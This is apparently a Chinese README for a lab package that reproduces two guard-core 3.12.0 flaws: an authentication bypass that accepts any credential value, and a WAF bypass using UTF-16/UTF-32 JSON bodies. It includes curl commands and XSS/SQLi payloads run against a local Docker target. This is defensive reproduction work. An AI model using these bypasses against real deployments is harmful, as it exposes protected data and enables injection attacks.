# guard-core 3.12.0 —— 复现镜像 + CVE-2026-156537 / CVE-2026-156538 复现交付

本目录是交付根目录。包含一个基于 `guard-core` **3.12.0**（PyPI `guard-core==3.12.0`，配套 FastAPI
适配器 `fastapi-guard==7.6.0`）的复现镜像（`role=repro`）与两条漏洞复现三件套（PoC / PCAP / 报告）：

- 种子 `CVE-2026-156537`（CWE-287，CVSS 3.1 **9.1 CRITICAL**）：`require_auth` /
  `api_key_auth` 装饰器认证绕过 —— `validate_auth_header()` 只检查 `Authorization` 头前缀
  （`Bearer `/`Basic `），`required_headers` 只检查 `X-API-Key` 头是否存在；任意值都被接受。
- 扩展 `CVE-2026-156538`（CVE.org 记录 CVSS 3.1 5.3 MEDIUM，`discovered_from=CVE-2026-156537`）：
  `detect_penetration_attempt()` 用严格 UTF-8 解码请求体，解码失败即跳过检测；BOM 标记的
  UTF-16/UTF-32 JSON 请求体可绕过 body 扫描，XSS/SQLi payload 到达 FastAPI 应用。

交付契约与证据：

- `MANIFEST.json` —— 镜像 digest、tar_sha256/tar_bytes、两条 CVE 条目、nonce、PCAP sha256/帧数
- `REPORT-CVE-2026-156537.md` / `REPORT-CVE-2026-156538.md` —— 漏洞复现报告
- `poc/cve-2026-156537.py` / `poc/cve-2026-156538.py` —— 可独立运行的 PoC（末行 `REPRO_VERDICT:`）
- `evidence/CVE-2026-156537.pcap` / `evidence/CVE-2026-156538.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-156537-nvd-candidates.md` —— NVD/CVE.org 扩展检索候选文档（通道 cveorg，
  已选 1 条 `CVE-2026-156538`，已复现 PASS）
- `guard-core_3.12.0.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156537 | PASS | 92 | evidence/CVE-2026-156537.pcap | poc/cve-2026-156537.py | REPORT-CVE-2026-156537.md | guard-core 3.12.0 镜像：无凭据 401 / 缺 X-API-Key 400 对照成立；Authorization: Bearer x、Basic y、X-API-Key: anything 三个装饰器保护端点均 200 并回读 CONFIDENTIAL/RESTRICTED 数据（ACC-156537-0001/PAYROLL-2026-12/customer-dump，响应含本次 nonce） |
| CVE-2026-156538 | PASS | 92 | evidence/CVE-2026-156538.pcap | poc/cve-2026-156538.py | REPORT-CVE-2026-156538.md | guard-core 3.12.0：同一 XSS/SQLi JSON body 以 UTF-8 发送被 guard 检测拦截 400（Suspicious activity detected），以 BOM 标记的 UTF-16/UTF-32 编码发送时 guard 的 strict UTF-8 decode 失败而跳过扫描，FastAPI 仍解析 JSON，4 个组合均 200 且应用落库 <script>alert(1)</script> / ' OR 1=1 --（响应含本次 nonce） |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i guard-core_3.12.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'guard-core:3.12.0$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `guard-core:3.12.0` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（与上游的差异）

- 基础镜像 `python:3.12-slim`（经本机镜像加速器拉取）；`pip install` 用 `requirements.txt`
  （`pip freeze` 固化依赖：`guard-core==3.12.0`、`fastapi_guard==7.6.0`、`fastapi==0.168.4`、
  `starlette==1.11.2`、`uvicorn==0.58.0`、`pydantic==2.14.4` 等 31 个包）。
- 构建材料归档在兄弟目录 `_build/docker/`（`Dockerfile`、`app.py`、`requirements.txt`；另有
  `fixed/` 下的 3.13.0 辅助对照应用，未交付）。
- `docker/app.py` 是一个最小 FastAPI 演示应用，监听 `0.0.0.0:8000`：
  - `GET /healthz` —— 存活校验
  - `GET /api/v1/account` —— `@guard.require_auth(type="bearer")`，返回 `CONFIDENTIAL` 账户数据
  - `GET /api/v1/legacy/payroll` —— `@guard.require_auth(type="basic")`，返回 `CONFIDENTIAL` 薪资数据
  - `GET /api/v1/admin/export` —— `@guard.api_key_auth(header_name="X-API-Key")`，返回 `RESTRICTED` 导出数据
  - `POST /api/v1/comments` —— 解析 JSON body 并回显 `{"stored":true,"comment":...}`（CVE-2026-156538 落点）
- `SecurityConfig`：`enable_redis=False`、`enable_rate_limiting=False`、`enable_ip_banning=False`、
  `enable_penetration_detection=True`（guard-core 默认值，保持开启）。
- 应用常量 `EXPECTED_BEARER_TOKEN` / `EXPECTED_BASIC_PASSWORD` / `EXPECTED_API_KEY` 代表「应用以为
  guard-core 会校验的真实凭据」；3.12.0 的装饰器从不使用它们（**这正是 CVE-2026-156537**）。
- 每个端点把请求头 `X-Repro-Nonce` 回显到响应 JSON 的 `repro_nonce` 字段（证据绑定用）。

## 启动与访问

```bash
docker run -dP --name guard156537-target "$IMG"      # -P 每次随机映射端口
PORT=$(docker port guard156537-target 8000/tcp | head -1 | sed 's/.*://')
echo "$PORT"
curl --noproxy '*' "http://127.0.0.1:$PORT/healthz"   # {"status":"ok","guard_core":"3.12.0"}
```

访问宿主机映射端口务必带 `--noproxy '*'`（或像 PoC 那样显式禁用代理）。

一键动态验证（抓包 + nonce 绑定 + 回写 MANIFEST）：

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-156537.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-156537 \
    --capture-port "$PORT" --iface lo --force --update-manifest --project "$PWD"

bash <kit>/scripts/repro-verify.sh poc/cve-2026-156538.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-156538 \
    --capture-port "$PORT" --iface lo --force --update-manifest --project "$PWD"
```

手工最小复现：

```bash
# CVE-2026-156537：无凭据 401，任意值 200
curl --noproxy '*' -sS -i "http://127.0.0.1:$PORT/api/v1/account" | head -1     # 401
curl --noproxy '*' -sS -H 'Authorization: Bearer x' "http://127.0.0.1:$PORT/api/v1/account"
curl --noproxy '*' -sS -H 'Authorization: Basic y' "http://127.0.0.1:$PORT/api/v1/legacy/payroll"
curl --noproxy '*' -sS -H 'X-API-Key: anything' "http://127.0.0.1:$PORT/api/v1/admin/export"

# CVE-2026-156538：UTF-8 JSON 被拦截 400；UTF-16(BOM) JSON 绕过 → 200 落库
printf '%s' '{"comment":"<script>alert(1)</script>"}' | curl --noproxy '*' -sS -i \
  -H 'Content-Type: application/json' --data-binary @- "http://127.0.0.1:$PORT/api/v1/comments" | head -1
python3 -c 'import json,sys;sys.stdout.buffer.write(json.dumps({"comment":"<script>alert(1)</script>"}).encode("utf-16"))' \
  | curl --noproxy '*' -sS -i -H 'Content-Type: application/json' --data-binary @- \
      "http://127.0.0.1:$PORT/api/v1/comments" | head -1
```

## 默认凭据

**无可用凭据体系**——镜像里没有真实用户/口令。应用里名为 `EXPECTED_*` 的常量只是演示「应用原本
期待 guard-core 校验凭据」的占位；3.12.0 的 `require_auth` / `api_key_auth` 不校验凭据内容：
任意 `Bearer <任意值>`、`Basic <任意值>`、`X-API-Key: <任意非空值>` 都被放行（这就是被复现的漏洞）。
对照行为：不带对应头时返回 401（Bearer/Basic）/ 400（缺 X-API-Key）。

## 已知现象（非缺陷，避免误判镜像坏了）

1. **缺少 X-API-Key 返回 400 而非 401**：`api_key_auth` 在 3.12.0 实现为
   `required_headers["X-API-Key"]="required"`，缺头由 `RequiredHeadersCheck` 返回 400
   `Missing required header: X-API-Key`。
2. **错误凭据也返回 200**：这是 CVE-2026-156537 的漏洞本质（3.12.0 不做凭据校验）。
   修复版 3.13.0 需要 `SecurityConfig.auth_verifier` 配置，未配置 verifier 时一律 401
   （`No auth verifier configured`）；配置后正确凭据 200 / 错误凭据 401（见报告 §6.2）。
3. **渗透检测命中返回 400 `Suspicious activity detected`**（不是 403）：本镜像
   `enable_ip_banning=False`，不会触发 IP 封禁 403。
4. **`fastapi-guard` 版本必须与 `guard-core` 配套**：3.12.0 配 `fastapi-guard 7.6.0`；
   `7.7.0` 起适配 3.13.0（import 会报 `cannot import name 'check_ip_access'`）。
5. **抓包可能 0 帧**：若自写 PoC 没有预热/收尾延迟，请参考交付 PoC 的 `sleep(0.6)` 与 `sleep(1.5)`。
6. **容器以 root 运行**：uvicorn 未设非 root 用户（不影响漏洞判定）。
7. **PyPI 上 guard-core 仅支持 Python 3.10–3.14**：宿主机若为更新 Python 无法直接 `pip install`，
   请在镜像内（Python 3.12）运行。

## 安全声明（必读）

该镜像**默认无认证地暴露受保护端点（任意 Bearer/Basic/API-key 可读敏感演示数据），并允许
UTF-16/UTF-32 JSON 请求体绕过 WAF 检测**。`docker run -P` 会把端口发布到宿主机所有接口。
**仅在隔离的本地实验网络使用，严禁暴露公网、办公网或任何不可信网络。** 用完及时
`docker rm -f guard156537-target`。

## 这个交付不展示什么（边界）

- 不展示其他适配器（flaskapi-guard / djapi-guard / tornadoapi-guard）的实际行为；只实测 FastAPI 适配器。
- 不展示真实下游危害（无浏览器渲染 XSS、无真实 SQL 执行）；`/api/v1/comments` 只是落库回显。
- 不展示 Redis / 分布式状态 / IP 封禁 / 速率限制相关行为（本镜像关闭）。
- 3.13.0 修复对照是本地辅助构建（未交付、未进 PCAP）；交付镜像为 3.12.0 漏洞版。
- 不展示容器逃逸或宿主影响。

## 目录

- `MANIFEST.json` —— 交付契约（镜像 digest/tar、CVE 条目、nonce、PCAP sha256/帧数）
- `REPORT-CVE-2026-156537.md` / `REPORT-CVE-2026-156538.md` —— 漏洞复现报告
- `poc/cve-2026-156537.py` / `poc/cve-2026-156538.py` —— 可独立运行的 PoC
- `evidence/CVE-2026-156537.pcap`、`evidence/CVE-2026-156538.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-156537-nvd-candidates.md` —— 扩展检索候选文档
- `guard-core_3.12.0.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）
